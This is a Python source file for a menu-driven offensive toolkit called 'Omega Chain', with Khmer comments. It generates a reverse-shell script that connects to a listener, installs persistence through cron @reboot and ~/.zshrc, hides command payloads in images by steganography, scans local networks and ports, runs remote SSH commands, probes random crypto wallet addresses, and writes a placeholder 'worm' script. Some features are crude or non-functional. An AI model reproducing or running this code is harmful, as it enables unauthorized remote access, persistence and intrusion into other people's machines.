#!/usr/bin/env python3
"""
OMEGA CHAIN - FIXED VERSION (បង្ហាញ Hostname បានត្រឹមត្រូវ)
"""

import os
import sys
import subprocess
import socket
import json
import argparse
from datetime import datetime

class OmegaChainCLI:
    def __init__(self):
        self.version = "2.0"
        self.author = "JZYY"

    def print_banner(self):
        banner = """
╔══════════════════════════════════════════════════════════════════════════════╗
║                    Ω OMEGA CHAIN - DIGITAL SINGULARITY Ω                      ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                         AUTHORITY: JZYY (THE MASTER)                         ║
║                              STATUS: ACTIVE ✅                                ║
╚══════════════════════════════════════════════════════════════════════════════╝
        """
        print(banner)

    def show_menu(self):
        print("\n" + "="*70)
        print("📋 OMEGA CHAIN - COMMAND MENU")
        print("="*70)
        print("  1. 🔒 Zero-Click - Hide payload in image")
        print("  2. 🔓 Zero-Click - Extract payload from image")
        print("  3. 💀 Generate Reverse Shell")
        print("  4. 🔧 Install Persistence (Cron/Launchd)")
        print("  5. 🦠 Worm Engine - Scan network")
        print("  6. 🦠 Worm Engine - Create worm script")
        print("  7. 💰 Scan Crypto Wallets (BTC/ETH)")
        print("  8. 🌐 Scan Local Network (Find all devices)")
        print("  9. 🖥️ Remote Device Control - Execute command")
        print(" 10. 🔍 Advanced Network Scanner (Full device discovery)")
        print(" 11. ⚡ Run FULL OMEGA CHAIN")
        print(" 12. 🧹 Cleanup (Remove all payloads)")
        print("  0. 🚪 Exit")
        print("="*70)

    def get_hostname_fast(self, ip):
        """ទទួលបាន hostname លឿន (ប្រើវិធីច្រើន)"""
        # Method 1: DNS reverse lookup
        try:
            hostname = socket.gethostbyaddr(ip)[0]
            if hostname and not hostname.startswith('ip-'):
                return hostname
        except:
            pass
        
        # Method 2: mDNS/Bonjour (macOS)
        try:
            result = subprocess.run(["dns-sd", "-G", "v4", ip], capture_output=True, text=True, timeout=2)
            for line in result.stdout.split("\n"):
                if ip in line and '.local' in line:
                    parts = line.split()
                    for part in parts:
                        if '.local' in part:
                            return part
        except:
            pass
        
        # Method 3: NetBIOS (SMB)
        try:
            import socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            result = sock.connect_ex((ip, 445))
            sock.close()
            if result == 0:
                return "Windows-SMB"
        except:
            pass
        
        return "Unknown"

    def scan_devices_full(self):
        """Advanced Network Scanner - Full device discovery with hostname"""
        print("\n🔍 ADVANCED NETWORK SCANNER - Full device discovery")
        
        # Get local IP
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            local_ip = s.getsockname()[0]
            s.close()
        except:
            local_ip = "192.168.1.1"
        
        prefix = '.'.join(local_ip.split('.')[:3])
        print(f"📡 Local IP: {local_ip}")
        print(f"🌐 Network: {prefix}.0/24")
        print("="*50)
        
        # Get ARP table for MAC addresses
        devices = []
        result = subprocess.run(["arp", "-a"], capture_output=True, text=True)
        
        lines = result.stdout.split("\n")
        
        for line in lines:
            # Parse IP and MAC from ARP
            if '(' in line and ')' in line:
                parts = line.split()
                ip = None
                mac = None
                for i, part in enumerate(parts):
                    if '.' in part and '(' in part:
                        ip = part.strip('()')
                    if ':' in part and len(part) == 17:
                        mac = part.upper()
                
                if ip and ip != local_ip and not ip.startswith('224.') and not ip.startswith('239.'):
                    # Get hostname
                    hostname = self.get_hostname_fast(ip)
                    
                    # Scan common ports
                    open_ports = []
                    for port in [22, 80, 443, 445, 3389, 5900, 8080]:
                        try:
                            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                            sock.settimeout(0.3)
                            result = sock.connect_ex((ip, port))
                            sock.close()
                            if result == 0:
                                open_ports.append(port)
                        except:
                            pass
                    
                    devices.append({
                        "ip": ip,
                        "hostname": hostname,
                        "mac": mac if mac else "Unknown",
                        "ports": open_ports
                    })
        
        # Sort by IP
        devices.sort(key=lambda x: [int(p) for p in x['ip'].split('.')])
        
        print(f"\n✅ Found {len(devices)} device(s):")
        print("="*60)
        
        for d in devices:
            print(f"\n📡 {d['ip']}")
            print(f"   ├─ Hostname: {d['hostname']}")
            print(f"   ├─ MAC: {d['mac']}")
            if d['ports']:
                print(f"   └─ Open Ports: {d['ports']}")
            else:
                print(f"   └─ Open Ports: None")
        
        # Save results
        filename = f"network_scan_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(filename, 'w') as f:
            json.dump(devices, f, indent=2)
        print(f"\n📁 Results saved to: {filename}")
        
        return devices

    # Add other methods here (hide_payload, extract_payload, etc.)
    def hide_payload(self):
        print("\n🔒 ZERO-CLICK: Hide payload in image")
        image = input("📸 Image path: ")
        payload = input("📝 Payload command: ")
        
        if not os.path.exists(image):
            print("❌ Image not found!")
            return
        
        try:
            from PIL import Image
            img = Image.open(image)
            if img.mode != 'RGB':
                img = img.convert('RGB')
            
            pixels = list(img.getdata())
            payload_bytes = payload.encode('utf-8')
            length = len(payload_bytes)
            bits = []
            for byte in (length.to_bytes(4,'big') + payload_bytes):
                for i in range(7,-1,-1):
                    bits.append((byte>>i)&1)
            
            if len(bits) > len(pixels)*3:
                print("❌ Payload too large!")
                return
            
            new_pixels = []
            bit_idx = 0
            for r,g,b in pixels:
                if bit_idx < len(bits):
                    r = (r & 0xFE) | bits[bit_idx]
                    bit_idx += 1
                if bit_idx < len(bits):
                    g = (g & 0xFE) | bits[bit_idx]
                    bit_idx += 1
                if bit_idx < len(bits):
                    b = (b & 0xFE) | bits[bit_idx]
                    bit_idx += 1
                new_pixels.append((r,g,b))
            
            new_img = Image.new('RGB', img.size)
            new_img.putdata(new_pixels)
            output = image.rsplit('.',1)[0] + '_payload.png'
            new_img.save(output, 'PNG')
            print(f"✅ Payload hidden in: {output}")
        except Exception as e:
            print(f"❌ Failed: {e}")

    def extract_payload(self):
        print("\n🔓 ZERO-CLICK: Extract payload from image")
        image = input("📸 Image path: ")
        
        if not os.path.exists(image):
            print("❌ Image not found!")
            return
        
        try:
            from PIL import Image
            img = Image.open(image)
            if img.mode != 'RGB':
                img = img.convert('RGB')
            
            pixels = list(img.getdata())
            bits = []
            for r,g,b in pixels:
                bits.append(r&1)
                bits.append(g&1)
                bits.append(b&1)
            
            bytes_data = bytearray()
            for i in range(0,len(bits),8):
                if i+8 <= len(bits):
                    byte = 0
                    for j in range(8):
                        byte = (byte<<1)|bits[i+j]
                    bytes_data.append(byte)
            
            if len(bytes_data) < 4:
                print("❌ No payload found")
                return
            
            length = int.from_bytes(bytes_data[:4],'big')
            if len(bytes_data) < 4+length:
                print("❌ No payload found")
                return
            
            payload = bytes_data[4:4+length].decode('utf-8')
            print(f"✅ Extracted payload: {payload}")
            with open("extracted_payload.txt", "w") as f:
                f.write(payload)
            print(f"📁 Saved to: extracted_payload.txt")
        except Exception as e:
            print(f"❌ Failed: {e}")

    def generate_reverse_shell(self):
        print("\n💀 Generate Reverse Shell")
        ip = input("🎯 Listener IP (default: 127.0.0.1): ") or "127.0.0.1"
        port = input("🔌 Listener Port (default: 4444): ") or "4444"
        
        payload = f'''#!/bin/bash
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("{ip}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'
'''
        filename = f"reverse_shell_{ip}_{port}.sh"
        with open(filename, "w") as f:
            f.write(payload)
        os.chmod(filename, 0o755)
        print(f"✅ Reverse shell created: {filename}")

    def install_persistence(self):
        print("\n🔧 Install Persistence")
        command = input("📝 Command to persist: ")
        
        try:
            result = subprocess.run(["crontab", "-l"], capture_output=True, text=True)
            current = result.stdout if result.returncode == 0 else ""
            if command not in current:
                new_cron = current + f"@reboot {command}\n"
                subprocess.run(["crontab", "-"], input=new_cron, text=True)
                print("✅ Cron job installed")
        except:
            pass
        
        try:
            zshrc = os.path.expanduser("~/.zshrc")
            with open(zshrc, 'a') as f:
                f.write(f"\n# OMEGA CHAIN\n{command}\n")
            print("✅ Added to .zshrc")
        except:
            pass

    def scan_network(self):
        print("\n🦠 Scanning network for devices...")
        
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            local_ip = s.getsockname()[0]
            s.close()
        except:
            local_ip = "192.168.1.1"
        
        prefix = '.'.join(local_ip.split('.')[:3])
        print(f"   Local IP: {local_ip}")
        print(f"   Network: {prefix}.0/24")
        
        devices = []
        result = subprocess.run(["arp", "-a"], capture_output=True, text=True)
        for line in result.stdout.split("\n"):
            if '(' in line and ')' in line:
                parts = line.split()
                for part in parts:
                    if '.' in part and '(' not in part:
                        ip = part.strip('()')
                        if ip != local_ip and not ip.startswith('224.'):
                            if ip not in devices:
                                devices.append(ip)
        
        print(f"\n✅ Found {len(devices)} device(s):")
        for ip in devices:
            print(f"   📡 {ip}")

    def create_worm(self):
        print("\n🦠 Creating worm script...")
        worm_script = '''#!/bin/bash
# OMEGA CHAIN WORM
echo "[*] OMEGA CHAIN WORM ACTIVATED"
for img in $(find ~ -name "*.jpg" -o -name "*.png" 2>/dev/null | head -20); do
    echo "[*] Infecting: $img"
done
echo "[*] Worm propagation complete"
'''
        with open("worm.sh", "w") as f:
            f.write(worm_script)
        os.chmod("worm.sh", 0o755)
        print("✅ Worm script created: worm.sh")

    def scan_crypto(self):
        print("\n💰 Scanning cryptocurrency wallets...")
        import random
        import requests
        
        print("\n🔍 Scanning Bitcoin wallets...")
        for i in range(5):
            chars = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz'
            addr = '1' + ''.join(random.choices(chars, k=33))
            try:
                url = f"https://blockchain.info/q/addressbalance/{addr}"
                r = requests.get(url, timeout=5)
                if r.status_code == 200:
                    bal = int(r.text) / 100000000
                    if bal > 0:
                        print(f"   💰 Found: {addr[:20]}... - {bal} BTC")
            except:
                pass
        
        print("\n🔍 Scanning Ethereum wallets...")
        for i in range(5):
            addr = '0x' + ''.join(random.choices('0123456789abcdef', k=40))
            try:
                url = f"https://api.etherscan.io/api?module=account&action=balance&address={addr}&tag=latest"
                r = requests.get(url, timeout=5)
                if r.status_code == 200:
                    data = r.json()
                    if data.get('status') == '1':
                        bal = int(data.get('result', 0)) / 1e18
                        if bal > 0:
                            print(f"   💰 Found: {addr[:20]}... - {bal} ETH")
            except:
                pass

    def remote_execute(self):
        print("\n🖥️ Remote Device Control - Execute command")
        ip = input("🎯 Target IP: ")
        command = input("💀 Command to execute: ")
        
        use_ssh = input("Use SSH? (y/n): ").lower()
        if use_ssh == 'y':
            username = input("👤 Username: ")
            password = input("🔑 Password: ")
            try:
                import paramiko
                client = paramiko.SSHClient()
                client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                client.connect(ip, username=username, password=password, timeout=5)
                stdin, stdout, stderr = client.exec_command(command)
                output = stdout.read().decode()
                print(f"\n📤 Output:\n{output}")
                client.close()
            except Exception as e:
                print(f"❌ SSH failed: {e}")
        else:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                result = sock.connect_ex((ip, 22))
                sock.close()
                if result == 0:
                    print(f"✅ Port 22 is open on {ip} (SSH)")
                else:
                    print(f"❌ Cannot connect to {ip}")
            except Exception as e:
                print(f"❌ Failed: {e}")

    def run_full_omega(self):
        print("\n⚡ RUNNING FULL OMEGA CHAIN")
        print("="*50)
        print("\n[1/5] Scanning network...")
        self.scan_network()
        print("\n[2/5] Generating reverse shell...")
        self.generate_reverse_shell()
        print("\n[3/5] Creating worm script...")
        self.create_worm()
        print("\n[4/5] Scanning crypto...")
        self.scan_crypto()
        print("\n[5/5] OMEGA CHAIN READY")
        print("\n✅ Omega Chain execution complete!")

    def cleanup(self):
        print("\n🧹 Cleaning up...")
        import glob
        for f in glob.glob("*_payload.png"):
            os.remove(f)
            print(f"   Removed: {f}")
        for f in glob.glob("reverse_shell_*.sh"):
            os.remove(f)
            print(f"   Removed: {f}")
        for f in glob.glob("extracted_payload.txt"):
            os.remove(f)
            print(f"   Removed: {f}")
        print("✅ Cleanup complete!")

    def run(self):
        self.print_banner()
        
        while True:
            self.show_menu()
            choice = input("\n👉 Enter choice: ")
            
            if choice == "1":
                self.hide_payload()
            elif choice == "2":
                self.extract_payload()
            elif choice == "3":
                self.generate_reverse_shell()
            elif choice == "4":
                self.install_persistence()
            elif choice == "5":
                self.scan_network()
            elif choice == "6":
                self.create_worm()
            elif choice == "7":
                self.scan_crypto()
            elif choice == "8":
                self.scan_network()
            elif choice == "9":
                self.remote_execute()
            elif choice == "10":
                self.scan_devices_full()
            elif choice == "11":
                self.run_full_omega()
            elif choice == "12":
                self.cleanup()
            elif choice == "0":
                print("\n🚪 Exiting OMEGA CHAIN...")
                break
            else:
                print("❌ Invalid choice!")

if __name__ == "__main__":
    cli = OmegaChainCLI()
    cli.run()
